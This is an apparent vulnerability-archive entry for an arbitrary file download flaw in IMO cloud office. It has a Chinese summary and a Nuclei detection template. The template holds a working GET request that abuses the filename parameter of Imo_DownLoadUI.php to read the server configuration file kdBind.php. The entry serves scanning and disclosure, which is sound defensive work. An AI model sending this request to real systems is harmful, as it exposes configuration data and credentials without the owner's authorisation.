---
title: 'imo-file-download: IMO - Arbitrary File Download'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IMO
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/imo/imo-file-download.yaml
biupoc_url: https://poc.biu.life/ti/ChvmaUgc_eOtg4ejvssS9krU3fsXB3ovdrVlnFnbUXCM40NlcyWTU3tcf_-65LcIp6B0sOmOYI_896qdSiI3PgE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/imo/imo-file-download.yaml
- https://s4e.io/tools/imo-cloud-office-arbitrary-file-download
---

# imo-file-download: IMO - Arbitrary File Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ChvmaUgc_eOtg4ejvssS9krU3fsXB3ovdrVlnFnbUXCM40NlcyWTU3tcf_-65LcIp6B0sOmOYI_896qdSiI3PgE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IMO
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The imo cloud office can read system sensitive files because the filename parameter of the /file/Placard/upload/Imo_DownLoadUI.php page is not strictly filtered.

## PoC

```yaml
id: imo-file-download

info:
  name: IMO - Arbitrary File Download
  author: ritikchaddha
  severity: high
  description: |
    The imo cloud office can read system sensitive files because the filename parameter of the /file/Placard/upload/Imo_DownLoadUI.php page is not strictly filtered.
  reference:
    - https://forum.butian.net/article/214
  classification:
    cwe-id: CWE-200,CWE-552
  metadata:
    max-request: 2
  tags: imo,file-download,vuln

http:
  - raw:
      - |
        GET /file/Placard/upload/Imo_DownLoadUI.php?cid=1&uid=1&type=1&filename=/OpenPlatform/config/kdBind.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<?php'
          - '$bindInfo = array'
        condition: and

      - type: word
        part: header
        words:
          - "application/octet-stream"
          - "filename=/home/www"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220041df5b5a8bb1c3155f5344da4e89a16e5946618fde4228adcc7d77aeb0a3e33022068f9fe8be41e246c823fe6196a62bed51d0dc3c8a89259e94ec4067b76a562da:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_imo-file-download-imo-arbitrary-file-download.yaml`](../../pocs/2025/2025_imo-file-download-imo-arbitrary-file-download.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/imo/imo-file-download.yaml
- https://s4e.io/tools/imo-cloud-office-arbitrary-file-download
